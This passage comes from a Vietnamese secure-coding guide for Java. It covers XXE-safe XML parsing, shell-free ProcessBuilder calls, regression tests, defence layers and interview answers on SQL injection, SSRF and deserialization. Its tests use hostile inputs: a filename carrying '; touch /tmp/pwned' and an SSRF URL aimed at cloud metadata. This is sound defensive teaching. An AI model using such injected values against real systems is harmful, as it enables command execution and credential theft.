    f.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true);
    f.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "");
    f.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "");
    f.setXIncludeAware(false);
    f.setExpandEntityReferences(false);
    return f.newDocumentBuilder().parse(xml);
}
```

Các điểm quyết định:

1. **`disallow-doctype-decl`** là biện pháp mạnh nhất: mọi tài liệu có `<!DOCTYPE` bị từ chối. Danh mục sản phẩm của đối tác không cần DTD.
2. **Các thiết lập còn lại là lớp dự phòng** khi bộ phân tích thực tế không phải Xerces của JDK (feature không được hỗ trợ sẽ ném exception, nên phát hiện được ngay khi chạy test).
3. **Giới hạn kích thước file** trước khi phân tích; với file lớn dùng StAX (`XMLInputFactory` với `SUPPORT_DTD=false` và `IS_SUPPORTING_EXTERNAL_ENTITIES=false`) để đọc theo luồng.

### 4.6 Kiểm chứng bằng test và công cụ

1. **Test hồi quy cho từng lỗ hổng đã sửa**, dùng đúng payload của pentest: `sort` chứa biểu thức trả 400; URL ảnh `https://169.254.169.254.nip.io/` bị từ chối; tải hoá đơn của khách khác trả 404; XML có DOCTYPE ném `SAXParseException`; JSON có `"verified": true` không làm đổi trạng thái.
2. **Phân tích tĩnh** trong CI: Semgrep hoặc CodeQL với bộ quy tắc Java phát hiện ghép chuỗi vào truy vấn, `ProcessBuilder` với `sh -c`, `ObjectInputStream`, `DocumentBuilderFactory` thiếu cấu hình.
3. **Quét phụ thuộc**: OWASP Dependency-Check, Dependabot hoặc Renovate cho các CVE như Log4Shell (bài [Threat modeling và quy trình an toàn](threat-modeling-secure-sdlc)).
4. **Quét động** (OWASP ZAP) trên staging, có xác thực, chạy định kỳ.
5. **Theo dõi trên production**: số request bị từ chối vì `sort` không hợp lệ, URL bị chặn, lỗi quyền database; đột biến là dấu hiệu có người đang dò.

### 4.7 Gọi chương trình ngoài an toàn: tạo ảnh thu nhỏ

Service ảnh của ShopNow dùng một công cụ dòng lệnh để tạo ảnh thu nhỏ cho định dạng mà thư viện Java không hỗ trợ tốt. Code cũ ghép tên file vào chuỗi lệnh chạy qua `sh -c`; bản sửa:

```java
public Path thumbnail(Path source, int width) throws IOException, InterruptedException {
    if (width < 32 || width > 2048) throw new IllegalArgumentException("Kích thước không hợp lệ");
    Path target = workDir.resolve(UUID.randomUUID() + ".webp");          // tên do server sinh
    Process p = new ProcessBuilder(
                "/usr/bin/magick",                                       // đường dẫn tuyệt đối, không dựa vào PATH
                "--", source.toString(),                                 // "--": phần sau không bị hiểu là tuỳ chọn
                "-resize", width + "x",
                target.toString())
            .directory(workDir.toFile())
            .redirectErrorStream(true)
            .start();
    if (!p.waitFor(20, TimeUnit.SECONDS)) {
        p.destroyForcibly();
        throw new IOException("Tạo ảnh thu nhỏ quá thời gian");
    }
    if (p.exitValue() != 0) throw new IOException("Công cụ ảnh trả lỗi " + p.exitValue());
    return target;
}
```

Các điểm quyết định:

1. **Danh sách tham số, không có shell**: mỗi phần tử là một đối số; `;`, `|`, `$(...)` trong tên file chỉ là ký tự, không được thông dịch. `source` và `target` đều là đường dẫn do server tạo, không chứa dữ liệu người dùng.
2. **`--` trước đối số do dữ liệu quyết định**: chặn trường hợp giá trị bắt đầu bằng `-` bị hiểu như tuỳ chọn của công cụ (tuỳ công cụ có hỗ trợ quy ước này hay không; kiểm tra tài liệu, nếu không thì từ chối giá trị bắt đầu bằng `-`).
3. **Số nguyên được kiểm tra khoảng** trước khi chuyển thành chuỗi; không có giá trị chuỗi tự do nào từ request đi vào lệnh.
4. **Giới hạn thời gian và tài nguyên**: công cụ xử lý ảnh từng có nhiều lỗ hổng khi gặp file được chế tạo đặc biệt; chạy trong container riêng với giới hạn CPU, bộ nhớ, không có mạng, và cấu hình chính sách của công cụ chỉ cho phép các định dạng ảnh cần thiết.

Kiểm chứng: test với tên file chứa `; touch /tmp/pwned` và với `width` âm; sau test, file `/tmp/pwned` không tồn tại và request trả lỗi kiểm tra đầu vào.

## 5. Bẫy thường gặp và sự cố

### 5.1 "Đã dùng JPA nên không có SQL injection"

- **Triệu chứng:** truy vấn native hoặc JPQL ghép chuỗi trong code báo cáo, `ORDER BY` động.
- **Cách phát hiện:** tìm `createQuery(`, `createNativeQuery(`, `@Query(... nativeQuery` có chuỗi động; `JpaSort.unsafe`.
- **Cách sửa:** tham số bind cho giá trị, danh sách cho phép cho định danh.

### 5.2 Danh sách chặn cho SSRF

- **Triệu chứng:** chặn chuỗi `169.254.169.254` và `localhost`, nhưng vẫn bị khai thác qua cách viết IP khác hoặc chuyển hướng.
- **Cách sửa:** kiểm tra IP sau phân giải, không đi theo chuyển hướng, egress proxy, IMDSv2.

### 5.3 Bộ phân tích XML mặc định

- **Triệu chứng:** file XML đọc được file cấu hình của server.
- **Cách sửa:** cấm DTD, tạo bộ phân tích qua một hàm dùng chung đã cấu hình.

### 5.4 Entity làm `@RequestBody`

- **Triệu chứng:** người dùng sửa được trường đặc quyền.
- **Cách sửa:** DTO riêng cho từng thao tác, ánh xạ tường minh.

:::pitfall Escape thủ công thay cho tham số hoá
Tự thay `'` bằng `''` trông như hiệu quả, nhưng bỏ sót các trường hợp phụ thuộc bảng mã, ký tự `\` ở một số chế độ của database, và ngữ cảnh không nằm trong dấu nháy (số, tên cột). Tham số bind là cách duy nhất đáng tin cho giá trị.
:::

## 6. Trade-off, so sánh và khi nào không dùng

| Lỗ hổng | Phòng thủ gốc | Lớp bổ sung |
|---|---|---|
| SQL injection | Tham số bind; danh sách cho phép cho định danh | Quyền database tối thiểu, WAF |
| Command injection | Không gọi shell; `ProcessBuilder` với danh sách tham số | Container không root, hệ thống file chỉ đọc |
| SSRF | Không tải URL người dùng; danh sách tên miền | Kiểm tra IP, egress proxy, IMDSv2, network policy |
| Path traversal | Không dùng tên file của người dùng | `normalize` + `startsWith`, object storage |
| XXE | Cấm DTD | Không dùng XML khi JSON đủ |
| Deserialization | Không dùng Java serialization với dữ liệu ngoài | `ObjectInputFilter`, quét gadget |
| Mass assignment | DTO theo thao tác | `@JsonIgnoreProperties`, review |

WAF (tường lửa ứng dụng web) chặn được payload phổ biến và mua thêm thời gian khi có lỗ hổng mới, nhưng bị vượt qua bằng biến thể và không hiểu ngữ nghĩa ứng dụng; nó là lớp bổ sung, không thay cho sửa code.

## 7. Vận hành production

- **Cưỡng chế ở lớp hạ tầng**: IMDSv2 bắt buộc; network policy chỉ cho phép service đi ra những đích cần thiết; egress proxy cho mọi lời gọi ra internet có URL do người dùng tác động.
- **Quyền tối thiểu** cho tài khoản database, role cloud, container; giới hạn thiệt hại khi injection xảy ra.
- **Cập nhật phụ thuộc** theo lịch, ưu tiên CVE nghiêm trọng có khai thác công khai; có quy trình vá khẩn cấp trong vài giờ cho lỗ hổng cỡ Log4Shell.
- **Log và cảnh báo** cho tín hiệu dò quét: lỗi cú pháp SQL từ ứng dụng, `permission denied` ở database, URL bị chặn bởi egress proxy, request bị từ chối vì tham số không hợp lệ tăng đột biến.
- **Pentest định kỳ** và chương trình nhận báo cáo lỗ hổng; mỗi phát hiện thành một test hồi quy và, nếu có thể, một quy tắc phân tích tĩnh.
- **Không lộ chi tiết lỗi**: lỗi SQL, stack trace trong response giúp kẻ tấn công dò nhanh hơn nhiều lần.

## 8. Góc phỏng vấn

:::interview "Chống SQL injection khi dùng JPA/Hibernate. Chỗ nào vẫn bị tiêm?"
Tham số bind tách dữ liệu khỏi câu lệnh ở mức giao thức (PostgreSQL gửi giá trị trong thông điệp Bind riêng), nên derived query, JPQL có `:param`, Criteria, Specification, native query có tham số đều an toàn. Vẫn bị tiêm khi ghép chuỗi vào JPQL (HQL injection) hoặc native SQL, khi `ORDER BY`, tên cột, tên bảng, hướng sắp xếp lấy từ request (định danh không tham số hoá được, phải ánh xạ qua danh sách cho phép), `JpaSort.unsafe`, second-order injection, và `LIKE` không escape gây quét toàn bảng. Lớp bổ sung: tài khoản database quyền tối thiểu, không lộ lỗi SQL, phân tích tĩnh trong CI.
:::

:::interview "SSRF là gì? Vì sao nguy hiểm trên cloud và chống thế nào?"
Kẻ tấn công khiến server gửi request tới đích họ chọn, tận dụng vị trí mạng của server: metadata cloud `169.254.169.254` trả thông tin đăng nhập tạm thời của role, dịch vụ nội bộ không xác thực, quét mạng. Vượt kiểm tra đơn giản bằng cách viết IP khác, chuyển hướng, DNS rebinding, khác biệt bộ phân tích URL. Chống: tránh tải URL người dùng (cho upload thay thế), danh sách tên miền cho phép, chỉ `https` và cổng chuẩn, kiểm tra mọi IP sau phân giải chặn dải nội bộ và link-local, không đi theo chuyển hướng, giới hạn kích thước và thời gian, egress proxy kiểm tra lúc kết nối, IMDSv2 bắt buộc với hop limit 1.
:::

:::interview "Deserialization không an toàn, mass assignment, path traversal: nhận diện và phòng tránh trong Java."
Deserialization: `ObjectInputStream` tạo đối tượng theo tên lớp trong dữ liệu, gadget chain trên classpath dẫn tới thực thi lệnh trước khi code kiểm tra kiểu; không dùng Java serialization cho dữ liệu ngoài, nếu buộc phải thì `ObjectInputFilter`; Jackson không bật default typing hay `Id.CLASS`. Mass assignment: bind request vào entity cho phép sửa trường đặc quyền; dùng DTO theo thao tác. Path traversal: tên file từ request ghép vào đường dẫn, `../` hoặc đường dẫn tuyệt đối thoát ra ngoài; lưu theo khoá do server sinh, `normalize` rồi `startsWith(base)`, kiểm tra quyền trên đối tượng.
:::

## Key takeaways

- Injection là dữ liệu bị bộ thông dịch hiểu như lệnh; sửa gốc bằng tách kênh dữ liệu (tham số bind), không bằng danh sách chặn.
- JPA vẫn có SQL injection ở truy vấn ghép chuỗi và `ORDER BY` động; định danh chỉ chọn từ danh sách cố định trong code.
- SSRF trên cloud là lối vào thông tin đăng nhập: kiểm tra IP sau phân giải, không theo chuyển hướng, egress proxy, IMDSv2.
- Không dùng tên file của người dùng làm đường dẫn; cấm DTD khi phân tích XML; không dùng Java serialization cho dữ liệu ngoài.
- Không bind request vào entity; DTO theo thao tác chặn mass assignment.
- Quyền tối thiểu, cập nhật phụ thuộc, phân tích tĩnh và test hồi quy là các lớp giữ cho lỗi không thành thảm hoạ.
